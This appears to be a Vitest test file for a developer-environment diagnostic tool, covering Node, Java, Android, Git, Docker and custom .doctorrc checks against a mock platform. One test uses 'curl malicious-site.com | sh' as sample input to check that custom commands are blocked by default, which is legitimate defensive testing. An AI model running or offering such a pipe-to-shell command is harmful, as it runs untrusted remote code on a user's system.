import { describe, it, expect } from 'vitest';
import { MockPlatformAdapter } from '../src/platform/mock.js';
import { nodeInstalledCheck } from '../src/checks/node/node-installed.js';
import { nodeVersionCheck } from '../src/checks/node/node-version.js';
import { packageManagerCheck } from '../src/checks/node/package-manager.js';
import { javaInstalledCheck } from '../src/checks/java/java-installed.js';
import { javaVersionCheck } from '../src/checks/java/java-version.js';
import { javaHomeCheck } from '../src/checks/java/java-home.js';
import { androidSdkCheck } from '../src/checks/android/android-sdk.js';
import { gitInstalledCheck } from '../src/checks/git/git-installed.js';
import { gitConfigCheck } from '../src/checks/git/git-config.js';
import { dockerDaemonCheck } from '../src/checks/docker/docker-daemon.js';
import { envMissingCheck } from '../src/checks/env/env-missing.js';
import { createCustomCheck } from '../src/checks/custom/custom-runner.js';
import type { DoctorContext } from '../src/types/context.js';

describe('Diagnostic Checks with MockPlatformAdapter', () => {
  const createMockContext = (mock: MockPlatformAdapter, overrides: Partial<DoctorContext> = {}): DoctorContext => ({
    cwd: '/workspace',
    platform: mock,
    project: {
      root: '/workspace',
      isGitRepo: true,
      hasNode: true,
      hasJava: false,
      hasAndroid: false,
      hasDocker: false,
      hasPython: false,
      lockfiles: [],
      ...overrides.project,
    },
    config: {
      ...overrides.config,
    },
    options: {
      ...overrides.options,
    },
  });

  describe('Node Checks', () => {
    it('passes when Node is installed', async () => {
      const mock = new MockPlatformAdapter({
        bins: { node: '/usr/local/bin/node' },
        commands: { 'node -v': { stdout: 'v20.10.0' } },
      });
      const ctx = createMockContext(mock);
      const res = await nodeInstalledCheck.run(ctx);
      expect(res.status).toBe('pass');
      expect(res.detectedValue).toBe('v20.10.0');
    });

    it('fails when Node is missing with helpful fix instructions', async () => {
      const mock = new MockPlatformAdapter();
      const ctx = createMockContext(mock);
      const res = await nodeInstalledCheck.run(ctx);
      expect(res.status).toBe('fail');
      expect(res.fix).toBeDefined();
      expect(res.fix?.suggestedVersionManager).toBe('fnm');
    });

    it('fails on Node version mismatch with version manager switch guidance', async () => {
      const mock = new MockPlatformAdapter({
        commands: { 'node -v': { stdout: 'v16.14.0' } },
        bins: { fnm: '/usr/local/bin/fnm' },
      });
      const ctx = createMockContext(mock, {
        project: {
          root: '/workspace',
          isGitRepo: true,
          hasNode: true,
          hasJava: false,
          hasAndroid: false,
          hasDocker: false,
          hasPython: false,
          lockfiles: [],
          expectedNodeVersion: {
            source: '.nvmrc',
            raw: '20.10.0',
            semverRange: '20.10.0',
          },
        },
      });

      const res = await nodeVersionCheck.run(ctx);
      expect(res.status).toBe('fail');
      expect(res.message).toContain('version mismatch');
      expect(res.fix?.command).toContain('fnm use 20.10.0');
    });
  });

  describe('Java Checks', () => {
    it('fails when Java is missing for a Java repository', async () => {
      const mock = new MockPlatformAdapter();
      const ctx = createMockContext(mock, {
        project: {
          root: '/workspace',
          isGitRepo: true,
          hasNode: false,
          hasJava: true,
          hasAndroid: false,
          hasDocker: false,
          hasPython: false,
          lockfiles: [],
        },
      });

      const res = await javaInstalledCheck.run(ctx);
      expect(res.status).toBe('fail');
      expect(res.fix?.suggestedVersionManager).toBe('sdkman');
    });

    it('fails when JAVA_HOME is not defined', async () => {
      const mock = new MockPlatformAdapter({
        bins: { java: '/usr/bin/java' },
        commands: { 'java -version': { stdout: 'openjdk version "17.0.8"' } },
      });
      const ctx = createMockContext(mock, {
        project: {
          root: '/workspace',
          isGitRepo: true,
          hasNode: false,
          hasJava: true,
          hasAndroid: false,
          hasDocker: false,
          hasPython: false,
          lockfiles: [],
        },
      });

      const res = await javaHomeCheck.run(ctx);
      expect(res.status).toBe('fail');
      expect(res.message).toContain('JAVA_HOME is not set');
    });
  });

  describe('Android Checks', () => {
    it('fails when Android SDK is missing', async () => {
      const mock = new MockPlatformAdapter();
      const ctx = createMockContext(mock, {
        project: {
          root: '/workspace',
          isGitRepo: true,
          hasNode: false,
          hasJava: false,
          hasAndroid: true,
          hasDocker: false,
          hasPython: false,
          lockfiles: [],
        },
      });

      const res = await androidSdkCheck.run(ctx);
      expect(res.status).toBe('fail');
      expect(res.message).toContain('ANDROID_HOME is not set');
    });

    it('passes when Android SDK is complete', async () => {
      const mock = new MockPlatformAdapter({
        env: { ANDROID_HOME: '/android-sdk' },
        files: {
          '/android-sdk/platform-tools/adb': 'binary',
          '/android-sdk/build-tools/34.0.0': 'directory',
          '/android-sdk/platforms/android-34': 'directory',
        },
      });
      const ctx = createMockContext(mock, {
        project: {
          root: '/workspace',
          isGitRepo: true,
          hasNode: false,
          hasJava: false,
          hasAndroid: true,
          hasDocker: false,
          hasPython: false,
          lockfiles: [],
        },
      });

      const res = await androidSdkCheck.run(ctx);
      expect(res.status).toBe('pass');
    });
  });

  describe('Git Checks', () => {
    it('is only applicable inside a git repository', async () => {
      const mock = new MockPlatformAdapter({
        bins: { git: '/usr/bin/git' },
      });
      const nonGitCtx = createMockContext(mock, {
        project: {
          root: '/workspace',
          isGitRepo: false,
          hasNode: false,
          hasJava: false,
          hasAndroid: false,
          hasDocker: false,
          hasPython: false,
          lockfiles: [],
        },
      });
      const gitCtx = createMockContext(mock);

      expect(await gitConfigCheck.isApplicable(nonGitCtx)).toBe(false);
      expect(await gitConfigCheck.isApplicable(gitCtx)).toBe(true);
    });

    it('warns when git user.name or user.email is missing', async () => {
      const mock = new MockPlatformAdapter({
        bins: { git: '/usr/bin/git' },
        commands: {
          'git --version': { stdout: 'git version 2.40.0' },
          'git config --get user.name': { stdout: '' },
          'git config --get user.email': { stdout: '' },
        },
      });
      const ctx = createMockContext(mock);

      const res = await gitConfigCheck.run(ctx);
      expect(res.status).toBe('warn');
      expect(res.message).toContain('Git identity is incomplete');
    });
  });

  describe('Docker Checks', () => {
    it('fails when docker daemon is not running', async () => {
      const mock = new MockPlatformAdapter({
        bins: { docker: '/usr/bin/docker' },
        commands: {
          'docker info': { exitCode: 1, stderr: 'Cannot connect to the Docker daemon' },
        },
      });
      const ctx = createMockContext(mock, {
        project: {
          root: '/workspace',
          isGitRepo: true,
          hasNode: false,
          hasJava: false,
          hasAndroid: false,
          hasDocker: true,
          hasPython: false,
          lockfiles: [],
        },
      });

      const res = await dockerDaemonCheck.run(ctx);
      expect(res.status).toBe('fail');
      expect(res.message).toContain('Docker daemon is not running');
    });
  });

  describe('Custom Checks from .doctorrc', () => {
    it('runs custom file existence check', async () => {
      const checkDef = createCustomCheck({
        id: 'custom.service_key',
        name: 'Service Key File',
        fileMustExist: 'secrets/credentials.json',
        severity: 'fail',
        explanation: 'The backend requires Google Cloud credentials to boot.',
      });

      const mockWithoutFile = new MockPlatformAdapter();
      const ctx1 = createMockContext(mockWithoutFile);
      const res1 = await checkDef.run(ctx1);
      expect(res1.status).toBe('fail');
      expect(res1.message).toContain('secrets/credentials.json');

      const mockWithFile = new MockPlatformAdapter({
        files: {
          '/workspace/secrets/credentials.json': '{}',
        },
      });
      const ctx2 = createMockContext(mockWithFile);
      const res2 = await checkDef.run(ctx2);
      expect(res2.status).toBe('pass');
    });

    it('blocks custom shell command execution unless allowCustomChecks is explicitly set', async () => {
      const checkDef = createCustomCheck({
        id: 'custom.untrusted_script',
        name: 'Run Custom Script',
        command: 'curl malicious-site.com | sh',
        severity: 'fail',
      });

      const mock = new MockPlatformAdapter();
      // By default without allowCustomChecks:
      const ctxUntrusted = createMockContext(mock);
      const resUntrusted = await checkDef.run(ctxUntrusted);
      expect(resUntrusted.status).toBe('warn');
      expect(resUntrusted.message).toContain('requires --allow-custom-checks');
      expect(mock.executedCommands.length).toBe(0); // Never executed!

      // When trusted with allowCustomChecks:
      mock.setCommand('curl malicious-site.com | sh', { exitCode: 0, stdout: 'ok' });
      const ctxTrusted = createMockContext(mock, {
        options: { allowCustomChecks: true },
      });
      const resTrusted = await checkDef.run(ctxTrusted);
      expect(resTrusted.status).toBe('pass');
      expect(mock.executedCommands.length).toBe(1);
    });
  });
});
